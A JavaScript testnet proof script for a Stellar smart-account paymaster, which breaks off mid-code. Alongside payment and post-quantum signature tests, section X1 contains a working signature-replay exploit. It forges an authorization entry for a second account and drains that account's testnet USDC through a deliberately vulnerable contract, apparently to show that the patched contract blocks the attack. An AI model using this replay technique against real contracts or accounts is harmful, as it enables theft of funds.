/**
 * Day-1 Live Testnet Proof & Spike Script (Protocol 30 "Bell").
 *
 * Executes and records into `deployments/spike-results.json`:
 *   A1. True 0.00 XLM Ed25519 C... smart account paying real Circle Testnet USDC via relay_with_fee
 *   A2. True 0.00 XLM ML-DSA-65 (CAP-87, context "stellar-soroban-auth/v1") smart account (2-pass sim)
 *       + negative check proving empty-context ML-DSA-65 signature is rejected (#2091)
 *   B.  CAP-84 W... muxed contract deposit + Tenant #1 sponsored relay_sponsored
 *   X1. Faithful OZ#1080 V1 (preimage 9) cross-account replay:
 *       - Unpatched oz1080-repro: ACCEPTS and drains victimB's real Circle USDC!
 *       - Patched tollbox-paymaster: REJECTS the swapped V1 auth entry!
 *   X2. Spent nonce rejection + X3. Tight max_oracle_age_secs=30 stale oracle rejection
 *
 * Never prints or writes secret keys.
 */
import { execFileSync } from "node:child_process";
import crypto from "node:crypto";
import fs from "node:fs";
import path from "node:path";
import { fileURLToPath } from "node:url";
import {
  Address,
  Asset,
  Contract,
  Keypair,
  Operation,
  StrKey,
  TransactionBuilder,
  hash,
  nativeToScVal,
  rpc,
  scValToNative,
  xdr,
} from "@stellar/stellar-sdk";
import { ml_dsa65 } from "@noble/post-quantum/ml-dsa.js";

const __dirname = path.dirname(fileURLToPath(import.meta.url));
const ROOT = path.resolve(__dirname, "..");
const MANIFEST = JSON.parse(fs.readFileSync(path.join(ROOT, "deployments", "testnet.json"), "utf8"));
const OUT_FILE = path.join(ROOT, "deployments", "spike-results.json");

const RPC_URL = MANIFEST.rpcUrl;
const NET_PASS = MANIFEST.networkPassphrase;
const server = new rpc.Server(RPC_URL);

const PAYMASTER_ID = MANIFEST.contracts.tollboxPaymaster.id;
const ACCOUNT_WASM_HASH = Buffer.from(MANIFEST.contracts.tollboxAccount.wasmHash, "hex");
const OZ1080_ID = MANIFEST.contracts.oz1080Repro.id;
const TARGET_ID = MANIFEST.contracts.demoTarget.id;
const TARGET_WASM_HASH = Buffer.from(MANIFEST.contracts.demoTarget.wasmHash, "hex");
const USDC_ID = MANIFEST.externalContracts.circleUsdcSac;
const USDC_ASSET = new Asset("USDC", "GBBD47IF6LWK7P7MDEVSCWR7DPUWV3NY3DTQEVFL4NAT4AQH3ZLLFLA5");
const MLDSA_CONTEXT = new TextEncoder().encode("stellar-soroban-auth/v1");
const EXPLORER = MANIFEST.explorerBase;

function getCliKeypair(alias) {
  const secret = execFileSync("stellar", ["keys", "secret", alias], {
    encoding: "utf8",
    stdio: ["ignore", "pipe", "pipe"],
  }).trim();
  return Keypair.fromSecret(secret);
}

async function fundFriendbot(pub) {
  const res = await fetch(`https://friendbot.stellar.org?addr=${encodeURIComponent(pub)}`);
  if (!res.ok) throw new Error(`Friendbot failed for ${pub}: ${res.status}`);
}

async function waitTx(txHash) {
  for (let i = 0; i < 40; i++) {
    const r = await server.getTransaction(txHash);
    if (r.status === rpc.Api.GetTransactionStatus.SUCCESS) return r;
    if (r.status === rpc.Api.GetTransactionStatus.FAILED) return r;
    await new Promise((res) => setTimeout(res, 1500));
  }
  throw new Error(`Timed out waiting for tx ${txHash}`);
}

async function buildSimAndSend(sourceKp, op, extraSigners = []) {
  const acct = await server.getAccount(sourceKp.publicKey());
  const tx = new TransactionBuilder(acct, { fee: "1000000", networkPassphrase: NET_PASS })
    .addOperation(op)
    .setTimeout(60)
    .build();
  const sim = await server.simulateTransaction(tx);
  if (rpc.Api.isSimulationError(sim)) {
    throw new Error(`Simulation error: ${sim.error}`);
  }
  const assembled = rpc.assembleTransaction(tx, sim).build();
  assembled.sign(sourceKp, ...extraSigners);
  const sent = await server.sendTransaction(assembled);
  if (sent.status !== "PENDING") {
    throw new Error(`sendTransaction rejected: ${JSON.stringify(sent)}`);
  }
  const final = await waitTx(sent.hash);
  if (final.status !== rpc.Api.GetTransactionStatus.SUCCESS) {
    throw new Error(`tx failed on-chain: ${sent.hash} status=${final.status}`);
  }
  const txXdr = assembled.toXDR("base64");
  return {
    hash: sent.hash,
    explorerUrl: `${EXPLORER}/tx/${sent.hash}`,
    ledger: final.ledger,
    feeCharged: final.resultXdr ? assembled.fee : null,
    txSizeBytes: Buffer.from(txXdr, "base64").length,
    returnValue: final.returnValue ? scValToNative(final.returnValue) : null,
    simCpu: sim.cost?.cpuInsns ?? null,
    simMem: sim.cost?.memBytes ?? null,
    minResourceFee: sim.minResourceFee ?? null,
    resultMeta: final.resultMetaXdr,
  };
}

async function deploySmartAccount(relayerKp, signerVariantScVal) {
  const salt = crypto.randomBytes(32);
  const op = Operation.createCustomContract({
    address: new Address(relayerKp.publicKey()),
    wasmHash: ACCOUNT_WASM_HASH,
    salt,
    constructorArgs: [signerVariantScVal],
  });
  const res = await buildSimAndSend(relayerKp, op);
  const contractId = String(res.returnValue);
  return { contractId, deployTx: res.hash, deployExplorer: res.explorerUrl };
}

async function usdcBalance(addrStr) {
  const acct = await server.getAccount(MANIFEST.relayerAddress);
  const tx = new TransactionBuilder(acct, { fee: "100000", networkPassphrase: NET_PASS })
    .addOperation(
      new Contract(USDC_ID).call("balance", new Address(addrStr).toScVal()),
    )
    .setTimeout(30)
    .build();
  const sim = await server.simulateTransaction(tx);
  if (rpc.Api.isSimulationError(sim)) throw new Error(`balance sim err: ${sim.error}`);
  return BigInt(scValToNative(sim.result.retval));
}

async function usdcAllowance(fromStr, spenderStr) {
  const acct = await server.getAccount(MANIFEST.relayerAddress);
  const tx = new TransactionBuilder(acct, { fee: "100000", networkPassphrase: NET_PASS })
    .addOperation(
      new Contract(USDC_ID).call(
        "allowance",
        new Address(fromStr).toScVal(),
        new Address(spenderStr).toScVal(),
      ),
    )
    .setTimeout(30)
    .build();
  const sim = await server.simulateTransaction(tx);
  if (rpc.Api.isSimulationError(sim)) throw new Error(`allowance sim err: ${sim.error}`);
  return BigInt(scValToNative(sim.result.retval));
}

async function readContract(contractId, fn, args = []) {
  const acct = await server.getAccount(MANIFEST.relayerAddress);
  const tx = new TransactionBuilder(acct, { fee: "100000", networkPassphrase: NET_PASS })
    .addOperation(new Contract(contractId).call(fn, ...args))
    .setTimeout(30)
    .build();
  const sim = await server.simulateTransaction(tx);
  if (rpc.Api.isSimulationError(sim)) throw new Error(`read ${fn} sim err: ${sim.error}`);
  return scValToNative(sim.result.retval);
}

/**
 * Signs a SorobanAuthorizationEntry using a custom `C...` smart account (`__check_auth`)
 * with either Ed25519 or FIPS 204 ML-DSA-65 (domain-separated context).
 * Performs explicit 2-pass simulation so ML-DSA-65 resource limits (3309 B sig + verify CPU)
 * are priced accurately by the RPC!
 */
async function executeCustomAccountCall({
  relayerKp,
  accountId,
  op,
  signPayloadFn,
  sigPlaceholderFn,
  label,
}) {
  const latest = await server.getLatestLedger();
  const expirationLedger = latest.sequence + 100;

  // Pass 1: discover required authorization tree (root + sub-invocations like token.transfer & stamp).
  const acct1 = await server.getAccount(relayerKp.publicKey());
  const tx1 = new TransactionBuilder(acct1, { fee: "1000000", networkPassphrase: NET_PASS })
    .addOperation(op)
    .setTimeout(60)
    .build();
  const sim1 = await server.simulateTransaction(tx1);
  if (rpc.Api.isSimulationError(sim1)) {
    throw new Error(`[${label}] Pass-1 sim failed: ${sim1.error}`);
  }
  const authEntries = sim1.result.auth || [];
  if (authEntries.length === 0) {
    throw new Error(`[${label}] Pass-1 returned zero auth entries`);
  }

  const networkId = hash(Buffer.from(NET_PASS));

  // Sign each entry matching accountId.
  const signedAuths = [];
  const placeholderAuths = [];
  for (const maybeRaw of authEntries) {
    const rawEntry =
      typeof maybeRaw === "string"
        ? xdr.SorobanAuthorizationEntry.fromXDR(maybeRaw, "base64")
        : maybeRaw;
    const creds = rawEntry.credentials;
    const credType = creds.type;
    if (
      credType !== "sorobanCredentialsAddress" &&
      credType !== "sorobanCredentialsAddressV2"
    ) {
      signedAuths.push(rawEntry);
      placeholderAuths.push(rawEntry);
      continue;
    }
    const addrCreds =
      credType === "sorobanCredentialsAddressV2" ? creds.addressV2 : creds.address;
    const addrStr = Address.fromScAddress(addrCreds.address).toString();
    if (addrStr !== accountId) {
      signedAuths.push(rawEntry);
      placeholderAuths.push(rawEntry);
      continue;
    }

    const nonce = addrCreds.nonce;
    const rootInv = rawEntry.rootInvocation;

    // Compute exact signature_payload matching credential version (V1 vs V2).
    const preimage =
      credType === "sorobanCredentialsAddressV2"
        ? xdr.HashIdPreimage.envelopeTypeSorobanAuthorizationWithAddress(
            new xdr.HashIdPreimageSorobanAuthorizationWithAddress({
              networkId,
              nonce,
              signatureExpirationLedger: expirationLedger,
              invocation: rootInv,
              address: addrCreds.address,
            }),
          )
        : xdr.HashIdPreimage.envelopeTypeSorobanAuthorization(
            new xdr.HashIdPreimageSorobanAuthorization({
              networkId,
              nonce,
              signatureExpirationLedger: expirationLedger,
              invocation: rootInv,
            }),
          );
    const payloadHash = hash(preimage.toXDR());
    const sigScVal = signPayloadFn(payloadHash);
    const placeholderScVal = sigPlaceholderFn();

    const makeEntry = (sig) => {
      const updatedCreds =
        credType === "sorobanCredentialsAddressV2"
          ? xdr.SorobanCredentials.sorobanCredentialsAddressV2(
              new xdr.SorobanAddressCredentials({
                address: addrCreds.address,
                nonce,
                signatureExpirationLedger: expirationLedger,
                signature: sig,
              }),
            )
          : xdr.SorobanCredentials.sorobanCredentialsAddress(
              new xdr.SorobanAddressCredentials({
                address: addrCreds.address,
                nonce,
                signatureExpirationLedger: expirationLedger,
                signature: sig,
              }),
            );
      return new xdr.SorobanAuthorizationEntry({
        credentials: updatedCreds,
        rootInvocation: rootInv,
      });
    };

    signedAuths.push(makeEntry(sigScVal));
    placeholderAuths.push(makeEntry(placeholderScVal));
  }

  // Pass 2: rebuild op with REAL signed auth entries and re-simulate so CPU/BW/fee match reality!
  const acct2 = await server.getAccount(relayerKp.publicKey());
  const op2 = Operation.invokeHostFunction({
    func: op.body.invokeHostFunctionOp.hostFunction,
    auth: signedAuths,
  });
  const tx2 = new TransactionBuilder(acct2, { fee: "5000000", networkPassphrase: NET_PASS })
    .addOperation(op2)
    .setTimeout(60)
    .build();
  const sim2 = await server.simulateTransaction(tx2);
  if (rpc.Api.isSimulationError(sim2)) {
    throw new Error(`[${label}] Pass-2 sim failed: ${sim2.error}`);
  }
  const assembled = rpc.assembleTransaction(tx2, sim2).build();
  assembled.sign(relayerKp);
  const txSizeBytes = Buffer.from(assembled.toXDR("base64"), "base64").length;
  const sent = await server.sendTransaction(assembled);
  if (sent.status !== "PENDING") {
    throw new Error(`[${label}] sendTransaction rejected: ${JSON.stringify(sent)}`);
  }
  const final = await waitTx(sent.hash);
  if (final.status !== rpc.Api.GetTransactionStatus.SUCCESS) {
    throw new Error(`[${label}] failed on-chain: ${sent.hash} ${final.status}`);
  }

  return {
    hash: sent.hash,
    explorerUrl: `${EXPLORER}/tx/${sent.hash}`,
    ledger: final.ledger,
    txSizeBytes,
    feeStroops: assembled.fee,
    minResourceFee: sim2.minResourceFee,
    pass1AuthCount: authEntries.length,
    cpuInsns: sim2.transactionData ? Number(sim2.transactionData.build().resources.instructions) : null,
    readBytes: sim2.transactionData ? Number(sim2.transactionData.build().resources.diskReadBytes) : null,
    writeBytes: sim2.transactionData ? Number(sim2.transactionData.build().resources.writeBytes) : null,
    returnValue: final.returnValue ? scValToNative(final.returnValue) : null,
  };
}

function buildV1AuthEntry({ accountAddr, nonce, expLedger, rootInvocation, signerKp }) {
  const networkId = hash(Buffer.from(NET_PASS));
  const preimage = xdr.HashIdPreimage.envelopeTypeSorobanAuthorization(
    new xdr.HashIdPreimageSorobanAuthorization({
      networkId,
      nonce: BigInt(nonce),
      signatureExpirationLedger: expLedger,
      invocation: rootInvocation,
    }),
  );
  const payload = hash(preimage.toXDR());
  const sig = signerKp.sign(payload);
  const vecSig = xdr.ScVal.scvVec([
    xdr.ScVal.scvMap([
      new xdr.ScMapEntry({ key: xdr.ScVal.scvSymbol("public_key"), val: xdr.ScVal.scvBytes(signerKp.rawPublicKey()) }),
      new xdr.ScMapEntry({ key: xdr.ScVal.scvSymbol("signature"), val: xdr.ScVal.scvBytes(sig) }),
    ]),
  ]);
  return new xdr.SorobanAuthorizationEntry({
    credentials: xdr.SorobanCredentials.sorobanCredentialsAddress(
      new xdr.SorobanAddressCredentials({
        address: new Address(accountAddr).toScAddress(),
        nonce: BigInt(nonce),
        signatureExpirationLedger: expLedger,
        signature: vecSig,
      }),
    ),
    rootInvocation,
  });
}

async function setupClassicVictimWithSharedSigner(relayerKp, sharedKp, spenderContractId) {
  const kp = Keypair.random();
  await fundFriendbot(kp.publicKey());

  // 1. Add shared signer (weight 1) + USDC trustline in one classic tx.
  const acct = await server.getAccount(kp.publicKey());
  const tx = new TransactionBuilder(acct, { fee: "100000", networkPassphrase: NET_PASS })
    .addOperation(
      Operation.setOptions({
        signer: { ed25519PublicKey: sharedKp.publicKey(), weight: 1 },
      }),
    )
    .addOperation(Operation.changeTrust({ asset: USDC_ASSET }))
    .setTimeout(60)
    .build();
  tx.sign(kp);
  const sent = await server.sendTransaction(tx);
  const done = await waitTx(sent.hash);
  if (done.status !== rpc.Api.GetTransactionStatus.SUCCESS) throw new Error(`setup victim failed: ${sent.hash}`);

  // 2. Fund 0.05 real Circle Testnet USDC from relayer.
  await buildSimAndSend(
    relayerKp,
    new Contract(USDC_ID).call(
      "transfer",
      new Address(relayerKp.publicKey()).toScVal(),
      new Address(kp.publicKey()).toScVal(),
      nativeToScVal(500_000n, { type: "i128" }),
    ),
  );

  // 3. Approve `spenderContractId` (Lazy allowance) for 0.02 USDC valid for +5000 ledgers.
  const latest = await server.getLatestLedger();
  await buildSimAndSend(
    kp,
    new Contract(USDC_ID).call(
      "approve",
      new Address(kp.publicKey()).toScVal(),
      new Address(spenderContractId).toScVal(),
      nativeToScVal(200_000n, { type: "i128" }),
      nativeToScVal(latest.sequence + 5000, { type: "u32" }),
    ),
  );
  return kp;
}

async function main() {
  const relayerKp = getCliKeypair("tollbox-relayer");
  const deployerKp = getCliKeypair("tollbox-deployer");
  const results = { runAt: new Date().toISOString(), network: "testnet", protocolVersion: 30 };

  const relayerUsdcStart = await usdcBalance(relayerKp.publicKey());
  console.log(`Relayer starting real Circle Testnet USDC: ${relayerUsdcStart} (${Number(relayerUsdcStart) / 1e7} USDC)`);
  results.relayerUsdcStart = relayerUsdcStart.toString();

  // ---------------- A1: Ed25519 True 0.00 XLM Smart Account ----------------
  console.log("\n=== [A1] Deploying true 0.00 XLM Ed25519 C... smart account ===");
  const edKp = Keypair.random();
  const edSignerVal = xdr.ScVal.scvVec([
    xdr.ScVal.scvSymbol("Ed25519"),
    xdr.ScVal.scvBytes(edKp.rawPublicKey()),
  ]);
  const edAcct = await deploySmartAccount(relayerKp, edSignerVal);
  console.log(`Ed25519 C... account: ${edAcct.contractId}`);

  // Drip 0.02 real Circle Testnet USDC (no XLM, no trustline!).
  const edDrip = await buildSimAndSend(
    relayerKp,
    new Contract(USDC_ID).call(
      "transfer",
      new Address(relayerKp.publicKey()).toScVal(),
      new Address(edAcct.contractId).toScVal(),
      nativeToScVal(200_000n, { type: "i128" }),
    ),
  );

  const latestA1 = await server.getLatestLedger();
  const stampArgsA1 = xdr.ScVal.scvVec([
    new Address(edAcct.contractId).toScVal(),
    xdr.ScVal.scvSymbol("ed0xlm"),
  ]);
  const opA1 = new Contract(PAYMASTER_ID).call(
    "relay_with_fee",
    new Address(edAcct.contractId).toScVal(),
    new Address(USDC_ID).toScVal(),
    new Address(relayerKp.publicKey()).toScVal(),
    nativeToScVal(20_000n, { type: "i128" }),
    nativeToScVal(100_000n, { type: "i128" }),
    nativeToScVal(latestA1.sequence + 100, { type: "u32" }),
    nativeToScVal(0n, { type: "u64" }),
    new Address(TARGET_ID).toScVal(),
    xdr.ScVal.scvBytes(TARGET_WASM_HASH),
    xdr.ScVal.scvSymbol("stamp"),
    stampArgsA1,
    nativeToScVal(900n, { type: "u64" }),
  );
  const a1Tx = await executeCustomAccountCall({
    relayerKp,
    accountId: edAcct.contractId,
    op: opA1,
    label: "A1-Ed25519",
    signPayloadFn: (payloadHash) =>
      xdr.ScVal.scvVec([
        xdr.ScVal.scvSymbol("Ed25519"),
        xdr.ScVal.scvBytes(edKp.sign(payloadHash)),
      ]),
    sigPlaceholderFn: () =>
      xdr.ScVal.scvVec([xdr.ScVal.scvSymbol("Ed25519"), xdr.ScVal.scvBytes(Buffer.alloc(64))]),
  });
  const edAllowAfter = await usdcAllowance(edAcct.contractId, PAYMASTER_ID);
  const edBalAfter = await usdcBalance(edAcct.contractId);
  console.log(`A1 SUCCESS: ${a1Tx.hash} | cpu=${a1Tx.cpuInsns} | txBytes=${a1Tx.txSizeBytes} | allowance=${edAllowAfter} | usdcLeft=${edBalAfter}`);
  results.flowA1_ed25519ZeroXlm = {
    accountId: edAcct.contractId,
    deployTx: edAcct.deployTx,
    dripTx: edDrip.hash,
    xlmBalance: "0.0000000",
    usdcAfter: edBalAfter.toString(),
    residualAllowanceOz875: edAllowAfter.toString(),
    ...a1Tx,
  };

  // ---------------- A2: ML-DSA-65 (CAP-87) True 0.00 XLM Post-Quantum Account ----------------
  console.log("\n=== [A2] Deploying true 0.00 XLM ML-DSA-65 C... smart account (CAP-87) ===");
  const pqKp = ml_dsa65.keygen();
  const pqSignerVal = xdr.ScVal.scvVec([
    xdr.ScVal.scvSymbol("MlDsa65"),
    xdr.ScVal.scvBytes(Buffer.from(pqKp.publicKey)),
  ]);
  const pqAcct = await deploySmartAccount(relayerKp, pqSignerVal);
  console.log(`ML-DSA-65 C... account: ${pqAcct.contractId}`);

  const pqDrip = await buildSimAndSend(
    relayerKp,
    new Contract(USDC_ID).call(
      "transfer",
      new Address(relayerKp.publicKey()).toScVal(),
      new Address(pqAcct.contractId).toScVal(),
      nativeToScVal(200_000n, { type: "i128" }),
    ),
  );

  const latestA2 = await server.getLatestLedger();
  const stampArgsA2 = xdr.ScVal.scvVec([
    new Address(pqAcct.contractId).toScVal(),
    xdr.ScVal.scvSymbol("pq0xlm"),
  ]);
  const makeOpA2 = (nonce, maxOracleAge = 900n) =>
    new Contract(PAYMASTER_ID).call(
      "relay_with_fee",
      new Address(pqAcct.contractId).toScVal(),
      new Address(USDC_ID).toScVal(),
      new Address(relayerKp.publicKey()).toScVal(),
      nativeToScVal(20_000n, { type: "i128" }),
      nativeToScVal(100_000n, { type: "i128" }),
      nativeToScVal(latestA2.sequence + 100, { type: "u32" }),
      nativeToScVal(BigInt(nonce), { type: "u64" }),
      new Address(TARGET_ID).toScVal(),
      xdr.ScVal.scvBytes(TARGET_WASM_HASH),
      xdr.ScVal.scvSymbol("stamp"),
      stampArgsA2,
      nativeToScVal(maxOracleAge, { type: "u64" }),
    );
  const a2Tx = await executeCustomAccountCall({
    relayerKp,
    accountId: pqAcct.contractId,
    op: makeOpA2(0),
    label: "A2-MLDSA65",
    signPayloadFn: (payloadHash) => {
      const sig = ml_dsa65.sign(new Uint8Array(payloadHash), pqKp.secretKey, {
        context: MLDSA_CONTEXT,
      });
      return xdr.ScVal.scvVec([
        xdr.ScVal.scvSymbol("MlDsa65"),
        xdr.ScVal.scvBytes(Buffer.from(sig)),
      ]);
    },
    sigPlaceholderFn: () =>
      xdr.ScVal.scvVec([xdr.ScVal.scvSymbol("MlDsa65"), xdr.ScVal.scvBytes(Buffer.alloc(3309))]),
  });
  console.log(`A2 ML-DSA-65 SUCCESS: ${a2Tx.hash} | cpu=${a2Tx.cpuInsns} | txBytes=${a2Tx.txSizeBytes} | fee=${a2Tx.feeStroops}`);

  // Negative check #2091: sign with EMPTY context -> MUST fail!
  let emptyCtxError = null;
  try {
    await executeCustomAccountCall({
      relayerKp,
      accountId: pqAcct.contractId,
      op: makeOpA2(1),
      label: "A2-EmptyCtx",
      signPayloadFn: (payloadHash) => {
        const sig = ml_dsa65.sign(new Uint8Array(payloadHash), pqKp.secretKey);
        return xdr.ScVal.scvVec([
          xdr.ScVal.scvSymbol("MlDsa65"),
          xdr.ScVal.scvBytes(Buffer.from(sig)),
        ]);
      },
      sigPlaceholderFn: () =>
        xdr.ScVal.scvVec([xdr.ScVal.scvSymbol("MlDsa65"), xdr.ScVal.scvBytes(Buffer.alloc(3309))]),
    });
  } catch (e) {
    emptyCtxError = e.message;
  }
  console.log(`A2 Empty-context rejection (#2091): ${emptyCtxError ? "REJECTED" : "UNEXPECTED PASS"}`);

  results.flowA2_mldsa65ZeroXlm = {
    accountId: pqAcct.contractId,
    deployTx: pqAcct.deployTx,
    dripTx: pqDrip.hash,
    context: "stellar-soroban-auth/v1",
    xlmBalance: "0.0000000",
    emptyContextRejected: Boolean(emptyCtxError),
    emptyContextError: emptyCtxError,
    ...a2Tx,
  };

  // ---------------- B: CAP-84 W... Muxed Deposit + Sponsored Relay ----------------
  console.log("\n=== [B] CAP-84 W... deposit + relay_sponsored ===");
  const muxW = StrKey.encodeMuxedContract(
    Buffer.concat([Buffer.from(Address.fromString(PAYMASTER_ID).toScAddress().contractId.value), Buffer.alloc(8)]),
  );
  // Build proper W... muxed contract ID using 64-bit big-endian mux ID = 202601!
  const idBuf = Buffer.alloc(8);
  idBuf.writeBigUInt64BE(202601n);
  const muxTargetStr = StrKey.encodeMuxedContract(
    Buffer.concat([Buffer.from(Address.fromString(PAYMASTER_ID).toScAddress().contractId.value), idBuf]),
  );
  console.log(`CAP-84 Muxed deposit address (W...): ${muxTargetStr}`);
  const muxDepositTx = await buildSimAndSend(
    relayerKp,
    new Contract(PAYMASTER_ID).call(
      "deposit_for_tenant",
      new Address(relayerKp.publicKey()).toScVal(),
      nativeToScVal(1n, { type: "u64" }),
      Address.fromString(muxTargetStr).toScVal(),
      new Address(USDC_ID).toScVal(),
      nativeToScVal(500_000n, { type: "i128" }),
    ),
  );
  // Sponsored call for `edAcct` (Wait: wait 2 ledgers to be safe, tenant min_cooldown=1)
  const latestB = await server.getLatestLedger();
  const sponsoredTx = await executeCustomAccountCall({
    relayerKp,
    accountId: edAcct.contractId,
    label: "B-Sponsored",
    op: new Contract(PAYMASTER_ID).call(
      "relay_sponsored",
      new Address(relayerKp.publicKey()).toScVal(),
      nativeToScVal(1n, { type: "u64" }),
      nativeToScVal(202601n, { type: "u64" }),
      new Address(edAcct.contractId).toScVal(),
      new Address(USDC_ID).toScVal(),
      nativeToScVal(20_000n, { type: "i128" }),
      nativeToScVal(latestB.sequence + 100, { type: "u32" }),
      nativeToScVal(1n, { type: "u64" }),
      new Address(TARGET_ID).toScVal(),
      xdr.ScVal.scvBytes(TARGET_WASM_HASH),
      xdr.ScVal.scvSymbol("ping"),
      xdr.ScVal.scvVec([xdr.ScVal.scvSymbol("mux26")]),
      nativeToScVal(900n, { type: "u64" }),
    ),
    signPayloadFn: (payloadHash) =>
      xdr.ScVal.scvVec([
        xdr.ScVal.scvSymbol("Ed25519"),
        xdr.ScVal.scvBytes(edKp.sign(payloadHash)),
      ]),
    sigPlaceholderFn: () =>
      xdr.ScVal.scvVec([xdr.ScVal.scvSymbol("Ed25519"), xdr.ScVal.scvBytes(Buffer.alloc(64))]),
  });
  const tenantBalAfter = await readContract(PAYMASTER_ID, "tenant_balance", [
    nativeToScVal(1n, { type: "u64" }),
    new Address(USDC_ID).toScVal(),
  ]);
  const tenantSpent = await readContract(PAYMASTER_ID, "tenant_day_spent", [
    nativeToScVal(1n, { type: "u64" }),
    new Address(USDC_ID).toScVal(),
  ]);
  console.log(`B CAP-84 W... SUCCESS: ${sponsoredTx.hash} | tenantBal=${tenantBalAfter} | spent=${tenantSpent}`);
  results.flowB_cap84Sponsored = {
    muxedAddress: muxTargetStr,
    muxId: "202601",
    depositTx: muxDepositTx.hash,
    sponsoredTx: sponsoredTx.hash,
    sponsoredExplorer: sponsoredTx.explorerUrl,
    tenantBalanceAfter: String(tenantBalAfter),
    tenantDaySpent: String(tenantSpent),
  };

  // ---------------- X1: OZ#1080 V1 (preimage 9) Side-by-Side Live Replay ----------------
  console.log("\n=== [X1] Live OZ#1080 V1 preimage-9 replay: oz1080-repro vs tollbox-paymaster ===");
  const sharedSigner = Keypair.random();
  const victimA = await setupClassicVictimWithSharedSigner(relayerKp, sharedSigner, OZ1080_ID);
  const victimB = await setupClassicVictimWithSharedSigner(relayerKp, sharedSigner, OZ1080_ID);
  const victimBBefore = await usdcBalance(victimB.publicKey());

  const latestX1 = await server.getLatestLedger();
  const expX1 = latestX1.sequence + 200;
  const pingArgs = [xdr.ScVal.scvSymbol("repy1")];

  // Signed root invocation on `oz1080-repro`: OMITS `user`!
  const reproRoot = new xdr.SorobanAuthorizedInvocation({
    function: xdr.SorobanAuthorizedFunction.sorobanAuthorizedFunctionTypeContractFn(
      new xdr.InvokeContractArgs({
        contractAddress: new Address(OZ1080_ID).toScAddress(),
        functionName: "collect_fee_and_invoke",
        args: [
          new Address(USDC_ID).toScVal(),
          nativeToScVal(100_000n, { type: "i128" }),
          nativeToScVal(expX1, { type: "u32" }),
          new Address(TARGET_ID).toScVal(),
          xdr.ScVal.scvSymbol("ping"),
          xdr.ScVal.scvVec(pingArgs),
        ],
      }),
    ),
    subInvocations: [],
  });

  // `sharedSigner` signs legacy V1 (preimage 9) auth entry intended for victimA:
  const victimANonce = BigInt("0x" + crypto.randomBytes(7).toString("hex"));
  const authForVictimA = buildV1AuthEntry({
    accountAddr: victimA.publicKey(),
    nonce: victimANonce,
    expLedger: expX1,
    rootInvocation: reproRoot,
    signerKp: sharedSigner,
  });

  // ATTACKER steals `signature` from victimA's auth entry, swaps address -> victimB!
  const stolenCreds = authForVictimA.credentials.address;
  const forgedForVictimB = new xdr.SorobanAuthorizationEntry({
    credentials: xdr.SorobanCredentials.sorobanCredentialsAddress(
      new xdr.SorobanAddressCredentials({
        address: new Address(victimB.publicKey()).toScAddress(),
        nonce: stolenCreds.nonce,
        signatureExpirationLedger: stolenCreds.signatureExpirationLedger,
        signature: stolenCreds.signature,
      }),
    ),
    rootInvocation: reproRoot,
  });

  const exploitCall = new Contract(OZ1080_ID).call(
    "collect_fee_and_invoke",
    new Address(USDC_ID).toScVal(),
    nativeToScVal(50_000n, { type: "i128" }),
    nativeToScVal(100_000n, { type: "i128" }),
    nativeToScVal(expX1, { type: "u32" }),
    new Address(TARGET_ID).toScVal(),
    xdr.ScVal.scvSymbol("ping"),
    xdr.ScVal.scvVec(pingArgs),
    new Address(victimB.publicKey()).toScVal(), // <-- VICTIM B!
    new Address(relayerKp.publicKey()).toScVal(),
  );
  const exploitOp = Operation.invokeHostFunction({
    func: exploitCall.body.invokeHostFunctionOp.hostFunction,
    auth: [forgedForVictimB],
  });
  const exploitAcct = await server.getAccount(relayerKp.publicKey());
  const exploitTx = new TransactionBuilder(exploitAcct, { fee: "1000000", networkPassphrase: NET_PASS })
    .addOperation(exploitOp)
    .setTimeout(60)
    .build();
  const exploitSim = await server.simulateTransaction(exploitTx);
  if (rpc.Api.isSimulationError(exploitSim)) {
    throw new Error(`UNEXPECTED: oz1080-repro rejected replay: ${exploitSim.error}`);
  }
  const exploitAssembled = rpc.assembleTransaction(exploitTx, exploitSim).build();
  exploitAssembled.sign(relayerKp);
  const exploitSent = await server.sendTransaction(exploitAssembled);
  const exploitFinal = await waitTx(exploitSent.hash);
  const victimBAfter = await usdcBalance(victimB.publicKey());
  console.log(`X1 EXPLOIT SUCCEEDED on oz1080-repro! tx=${exploitSent.hash} | victimB ${victimBBefore} -> ${victimBAfter}`);

  // Now fire the EXACT SAME swapped-address V1 attack at `tollbox-paymaster`!
  const tbRoot = new xdr.SorobanAuthorizedInvocation({
    function: xdr.SorobanAuthorizedFunction.sorobanAuthorizedFunctionTypeContractFn(
      new xdr.InvokeContractArgs({
        contractAddress: new Address(PAYMASTER_ID).toScAddress(),
        functionName: "relay_with_fee",
        args: [
          new Address(victimA.publicKey()).toScVal(), // <-- victimA IS SIGNED!
          new Address(USDC_ID).toScVal(),
          new Address(relayerKp.publicKey()).toScVal(),
          nativeToScVal(20_000n, { type: "i128" }),
          nativeToScVal(100_000n, { type: "i128" }),
          nativeToScVal(expX1, { type: "u32" }),
          nativeToScVal(0n, { type: "u64" }),
          new Address(TARGET_ID).toScVal(),
          xdr.ScVal.scvBytes(TARGET_WASM_HASH),
          xdr.ScVal.scvSymbol("ping"),
          xdr.ScVal.scvVec(pingArgs),
          nativeToScVal(900n, { type: "u64" }),
        ],
      }),
    ),
    subInvocations: [
      new xdr.SorobanAuthorizedInvocation({
        function: xdr.SorobanAuthorizedFunction.sorobanAuthorizedFunctionTypeContractFn(
          new xdr.InvokeContractArgs({
            contractAddress: new Address(USDC_ID).toScAddress(),
            functionName: "transfer",
            args: [
              new Address(victimA.publicKey()).toScVal(),
              new Address(relayerKp.publicKey()).toScVal(),
              nativeToScVal(50_000n, { type: "i128" }),
            ],
          }),
        ),
        subInvocations: [],
      }),
    ],
  });
  const tbAuthForA = buildV1AuthEntry({
    accountAddr: victimA.publicKey(),
    nonce: BigInt("0x" + crypto.randomBytes(7).toString("hex")),
    expLedger: expX1,
    rootInvocation: tbRoot,
    signerKp: sharedSigner,
  });
  const tbCreds = tbAuthForA.credentials.address;
  const tbForgedForB = new xdr.SorobanAuthorizationEntry({
    credentials: xdr.SorobanCredentials.sorobanCredentialsAddress(
      new xdr.SorobanAddressCredentials({
        address: new Address(victimB.publicKey()).toScAddress(),
        nonce: tbCreds.nonce,
        signatureExpirationLedger: tbCreds.signatureExpirationLedger,
        signature: tbCreds.signature,
      }),
    ),
    rootInvocation: tbRoot,
  });
  const tbAttackCall = new Contract(PAYMASTER_ID).call(
    "relay_with_fee",
    new Address(victimB.publicKey()).toScVal(),
    new Address(USDC_ID).toScVal(),
    new Address(relayerKp.publicKey()).toScVal(),
    nativeToScVal(20_000n, { type: "i128" }),
